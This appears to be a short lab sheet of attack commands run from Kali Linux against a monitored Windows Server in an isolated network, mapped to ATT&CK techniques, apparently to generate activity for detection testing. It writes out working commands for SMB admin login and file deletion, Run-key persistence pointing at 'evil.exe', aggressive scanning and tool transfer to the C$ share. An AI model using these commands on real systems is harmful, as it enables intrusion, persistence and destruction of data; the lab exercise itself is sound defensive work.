# Attack commands

Run from Kali Linux against the monitored Windows Server, inside an isolated VMware network.

## 1. Remote access over SMB · T1021.002

Checks that the file service is open, connects to a share as Administrator, and deletes a file.

```bash
nmap -p 445 --script smb-enum-shares $VICTIM_IP
smbclient //$VICTIM_IP/SharedDocs -U "Administrator"
smb: \> del important_file.txt
```

## 2. Persistence with a Run key · T1547.001

Programs listed under this key start every time a user signs in.

```bash
impacket-reg Administrator:'<password>'@$VICTIM_IP add \
  -keyName "HKLM\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run" \
  -v "EvilApp" -vt REG_SZ -vd "C:\\Windows\\Temp\\evil.exe"
```

## 3. Service scan · T1046

```bash
nmap -sV -A -T4 $VICTIM_IP
```

## 4. Tool transfer to an admin share · T1570

`fakeword.exe` is a harmless stand-in for a malicious program.

```bash
smbclient //$VICTIM_IP/C$ -U "Administrator"
smb: \> cd Windows\Temp
smb: \Windows\Temp\> put /tmp/fakeword.exe fakeword.exe
```
